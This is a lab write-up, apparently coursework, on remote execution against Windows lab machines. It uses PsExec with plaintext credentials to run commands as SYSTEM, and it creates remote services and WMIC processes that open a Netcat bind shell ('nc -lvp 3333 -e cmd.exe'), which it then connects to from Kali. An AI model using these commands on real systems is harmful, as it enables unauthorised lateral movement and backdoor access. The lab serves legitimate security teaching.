# Lab 12 – Running Commands on Remote Windows Machines (PsExec, SC, WMIC, Netcat)

## Objective
Use `psexec`, `sc`, `netstat`, `wmic`, and Netcat to execute commands remotely between Windows 10 and Windows 7 hosts, create/start/delete remote services, establish reverse shells, and remotely manage processes.

## 1. PsExec — Running Commands as SYSTEM

**Q1 — Running commands as SYSTEM** uses the `-s` flag:
```cmd
C:\> psexec \\192.168.159.144 -u Georgia -p password123 -s whoami
```
**Result:** Output confirmed the command executed as **SYSTEM**.

![Step 1](screenshots/step01.png)

**Q2 —** Running `netstat -na` showed an established connection between Windows 7 and Windows 10, confirming the PsExec session.

![Step 2](screenshots/step02.png)
![Step 3](screenshots/step03.png)

**Q3 — Ports used for the connection:**
- **Port 445 (SMB)** on Windows 10 ↔ **port 49175** on Windows 7.
- A dynamic port **49669** on Windows 10 ↔ **port 49177** on Windows 7 (another connection in the session).

## 2. Interactive PsExec Shell
```cmd
C:\> psexec \\192.168.159.144 -u Georgia -p password123 ipconfig
C:\> psexec \\192.168.159.144 -u Georgia -p password123 whoami
C:\> psexec \\192.168.159.144 -u Georgia -p password123 cmd.exe
```

From the remote shell:
```cmd
C:\> hostname
C:\> netstat -na
```

**Summary of ports used:** Local (Windows 10): 445, 49669 — Remote (Windows 7): 49175, 49177. Typed `exit` to close the session.

![Step 4](screenshots/step04.png)
![Step 5](screenshots/step05.png)
![Step 6](screenshots/step06.png)
![Step 7](screenshots/step07.png)
![Step 8](screenshots/step08.png)

## 3. Switching Roles — Windows 10 Attacking Windows 7
Established an SMB session and created/started a remote Netcat-based service:

```cmd
C:\> net use \\192.168.159.135 password /u:georgia
C:\> sc \\192.168.159.135 create myservice binpath= "C:\Tools\nc -lvp 3333 -e cmd.exe"
C:\> netstat -nao 1 | find "3333"
C:\> sc \\192.168.159.135 start myservice
```

**Result:** On Windows 7, `netstat` showed TCP port 3333 in **LISTENING** state. After some time, Windows 10 showed an error message (service likely stopped/crashed).

![Step 9](screenshots/step09.png)
![Step 10](screenshots/step10.png)
![Step 11](screenshots/step11.png)
![Step 12](screenshots/step12.png)
![Step 13](screenshots/step13.png)
![Step 14](screenshots/step14.png)

The service was then deleted and recreated using `cmd.exe /k`:
```cmd
C:\> sc \\192.168.159.135 create myservice1 binpath= "cmd.exe /k c:\tools\nc -lvp 3333 -e cmd.exe"
C:\> sc \\192.168.159.135 start myservice1
```

The target (Windows 7) kept displaying lines confirming port 3333 was listening.

![Step 15](screenshots/step15.png)
![Step 16](screenshots/step16.png)
![Step 17](screenshots/step17.png)

## 4. Connecting from Kali via Netcat
```bash
nc -nv 192.168.159.135 3333
```

**Result:** Received a command shell with **local SYSTEM privileges**, created by the `myservice1` service. Verified with `hostname` and `whoami`. On Windows 7, `netstat` showed TCP port 3333 in **ESTABLISHED** state.

Cleanup:
```cmd
C:\> sc \\192.168.159.135 delete myservice1
C:\> net use \\192.168.159.135 /del
```

![Step 18](screenshots/step18.png)
![Step 19](screenshots/step19.png)
![Step 20](screenshots/step20.png)
![Step 21](screenshots/step21.png)
![Step 22](screenshots/step22.png)

## 5. Netcat Backdoor via WMIC
```cmd
wmic /node:192.168.159.135 /user:georgia /password:password process call create "C:\Tools\nc -lvp 3333 -e cmd.exe"
```

Connected from Kali:
```bash
nc -nv <Windows7_IP> 3333
```

![Step 23](screenshots/step23.png)
![Step 24](screenshots/step24.png)

## 6. Remote Process Management with WMIC
Opened Notepad on Windows 7. From Windows 10, listed remote processes:

```cmd
C:\> wmic /node:192.168.159.135 /user:georgia /password:password process list brief
```

Identified Notepad's **Process_Id = 3544**, then killed it remotely:

```cmd
C:\> wmic /node:192.168.159.135 /user:georgia /password:password process where processid="3544" delete
```

**Result:** Returning to Windows 7, the Notepad window was closed/killed.

![Step 25](screenshots/step25.png)
![Step 26](screenshots/step26.png)
![Step 27](screenshots/step27.png)
![Step 28](screenshots/step28.png)

## Key Takeaways
- `psexec` with valid admin credentials can execute arbitrary commands remotely, including as SYSTEM (`-s`).
- `sc` can remotely create, start, and delete Windows services — a common technique for establishing remote shells/backdoors.
- `wmic /node:` enables remote process listing and termination without needing an interactive session.
- Open ports tied to SMB (445) and dynamic RPC ports are visible via `netstat` during these remote-execution sessions and can serve as detection indicators.
